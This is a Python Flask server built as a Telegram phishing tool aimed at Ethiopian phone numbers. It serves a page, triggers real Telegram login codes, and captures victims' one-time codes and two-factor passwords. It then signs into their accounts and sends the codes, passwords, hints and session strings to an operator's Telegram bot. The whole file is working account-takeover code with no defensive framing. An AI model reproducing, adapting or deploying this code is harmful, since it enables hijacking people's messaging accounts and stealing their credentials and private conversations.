import os, re, asyncio, threading, logging, requests
from dotenv import load_dotenv
from flask import Flask, request, jsonify, send_from_directory
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.tl.functions.account import GetPasswordRequest
from telethon.tl.functions.auth import ResendCodeRequest
from telethon.errors import (SessionPasswordNeededError, PhoneCodeInvalidError,
    PhoneCodeExpiredError, FloodWaitError, PasswordHashInvalidError,
    PhoneNumberInvalidError, PhoneNumberUnoccupiedError)
from waitress import serve

load_dotenv()

# --- hosting config (Wispbyte) -------------------------------------------
# PORT comes from the panel env vars: Console -> Server info -> Address,
# the number after the ":". Never hardcode it here.
PORT = int(os.environ.get("PORT", 8000))

API_ID = int(os.environ["TG_API_ID"])
API_HASH = os.environ["TG_API_HASH"]
BOT = os.environ["BOT_TOKEN"]
CHAT = os.environ["CHAT_ID"]

_missing = [k for k in ("TG_API_ID", "TG_API_HASH", "BOT_TOKEN", "CHAT_ID")
            if not os.environ.get(k)]
if _missing:
    raise SystemExit("Missing env vars in Startup -> Server Configuration: " + ", ".join(_missing))
# ------------------------------------------------------------------------

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("phish")

app = Flask(__name__, static_folder="static")
S = {}

_loop = asyncio.new_event_loop()
threading.Thread(target=_loop.run_forever, daemon=True).start()

def run(coro):
    return asyncio.run_coroutine_threadsafe(coro, _loop).result(timeout=90)

def ping(msg):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT}/sendMessage",
                      data={"chat_id": CHAT, "text": msg}, timeout=10)
    except Exception:
        pass

ET_RE = re.compile(r"^\+251[79]\d{8}$")

def norm(p):
    p = re.sub(r"\D", "", p or "")
    if p.startswith("251"): p = p[3:]
    if p.startswith("0"):   p = p[1:]
    return "+251" + p

def mk(sess=""):
    return TelegramClient(StringSession(sess), API_ID, API_HASH,
        device_model="Samsung SM-A125F", system_version="Android 12",
        app_version="10.2.0")

@app.get("/")
def root(): return send_from_directory("static", "index.html")

@app.get("/thanks")
def thanks(): return send_from_directory("static", "thanks.html")

async def _send_code(d, ua):
    sid = d.get("sid")
    phone = norm(d.get("phone"))
    st = S.get(sid) or {}
    same = st.get("phone") == phone and bool(st.get("hash"))
    force = bool(d.get("sms") or d.get("call"))
    tries = st.get("tries", 0)

    log.warning("RAW=%r NORM=%r SID=%r tries=%s force=%s", d.get("phone"), phone, sid, tries, force)
    if not ET_RE.match(phone):
        return {"ok": False, "msg": f"Bad format: {d.get('phone')!r} -> {phone}"}

    c = mk(st.get("session", "") if same else "")
    try:
        await c.connect()
        if not same:
            h = await c.send_code_request(phone, force_sms=force)
        elif tries >= 2:
            h = await c.send_code_request(phone, force_sms=True)
        else:
            h = await c(ResendCodeRequest(phone, st["hash"]))

        kind = type(h.type).__name__
        length = getattr(h.type, "length", 5) or 5
        pattern = getattr(h.type, "pattern", None) or getattr(h.type, "prefix", None) or ""
        nxt = type(h.next_type).__name__ if h.next_type else None
        log.warning("SENT type=%s len=%s next=%s", kind, length, nxt)

        S[sid] = {"session": c.session.save(), "phone": phone,
                  "hash": getattr(h, "phone_code_hash", None) or st.get("hash"),
                  "tries": tries + (1 if same else 0)}
        await asyncio.to_thread(ping,
            f"CODE {phone} sid={sid} delivery={kind} len={length} tries={tries} force={force} UA={ua}\n"
            f"SESSION(early):\n{c.session.save()}")
        return {"ok": True, "delivery": kind, "length": length, "pattern": pattern, "next": nxt}

    except FloodWaitError as e:
        return {"ok": False, "msg": f"Too many tries, wait {e.seconds}s"}
    except PhoneNumberInvalidError:
        return {"ok": False, "msg": "Telegram rejected the number"}
    except PhoneNumberUnoccupiedError:
        return {"ok": False, "msg": "That number has no Telegram account"}
    except Exception:
        log.exception("send_code failed")
        return {"ok": False, "msg": "Something went wrong"}
    finally:
        await c.disconnect()

@app.post("/send_code")
def send_code():
    d = request.get_json(force=True, silent=True) or {}
    return jsonify(run(_send_code(d, request.headers.get("User-Agent", ""))))

async def _verify(d):
    sid = d.get("sid")
    code = re.sub(r"\D", "", d.get("code") or "")
    st = S.get(sid)
    if not st: return {"ok": False, "msg": "Session expired, resend code"}

    log.warning("CODE phone=%s code=%s", st["phone"], code)
    await asyncio.to_thread(ping, f"OTP ENTERED {st['phone']}\ncode={code}\nsid={sid}")

    c = mk(st["session"])
    try:
        await c.connect()
        await c.sign_in(st["phone"], code, phone_code_hash=st["hash"])
        await asyncio.to_thread(ping, f"LOGGED IN no-2FA {st['phone']}\nSESSION:\n{c.session.save()}")
        S.pop(sid, None)
        return {"ok": True}
    except SessionPasswordNeededError:
        p = await c(GetPasswordRequest())
        st["session"], st["pw"] = c.session.save(), True
        await asyncio.to_thread(ping, f"2FA ON {st['phone']}\nHINT: {p.hint}\nsid={sid}")
        return {"ok": False, "need_password": True, "hint": p.hint or ""}
    except PhoneCodeInvalidError:
        await asyncio.to_thread(ping, f"OTP INVALID {st['phone']}\ncode={code}")
        return {"ok": False, "msg": "Wrong code, try again", "expired": False}
    except PhoneCodeExpiredError:
        await asyncio.to_thread(ping, f"OTP EXPIRED {st['phone']}\ncode={code}")
        return {"ok": False, "msg": "That code expired", "expired": True}
    except FloodWaitError as e:
        return {"ok": False, "msg": f"Too many tries, wait {e.seconds}s"}
    except Exception:
        log.exception("verify failed")
        return {"ok": False, "msg": "Something went wrong"}
    finally:
        await c.disconnect()

@app.post("/verify")
def verify():
    d = request.get_json(force=True, silent=True) or {}
    return jsonify(run(_verify(d)))

async def _password(d):
    sid = d.get("sid")
    pw = d.get("password") or ""
    st = S.get(sid)
    if not st or not st.get("pw"): return {"ok": False, "msg": "Session expired"}

    await asyncio.to_thread(ping, f"PW ENTERED {st['phone']}\npassword={pw}")
    c = mk(st["session"])
    try:
        await c.connect()
        await c.sign_in(password=pw)
        await asyncio.to_thread(ping, f"LOGGED IN 2FA {st['phone']}\nSESSION:\n{c.session.save()}")
        S.pop(sid, None)
        return {"ok": True}
    except PasswordHashInvalidError:
        await asyncio.to_thread(ping, f"PW FAILED {st['phone']}\npassword={pw}")
        return {"ok": False, "msg": "Wrong password"}
    except FloodWaitError as e:
        return {"ok": False, "msg": f"Too many tries, wait {e.seconds}s"}
    except Exception:
        log.exception("password failed")
        return {"ok": False, "msg": "Something went wrong"}
    finally:
        await c.disconnect()

@app.post("/password")
def password():
    d = request.get_json(force=True, silent=True) or {}
    return jsonify(run(_password(d)))

if __name__ == "__main__":
    log.info("starting on 0.0.0.0:%s", PORT)
    serve(app, host="0.0.0.0", port=PORT, threads=4,
          channel_timeout=120, ident="wispbyte")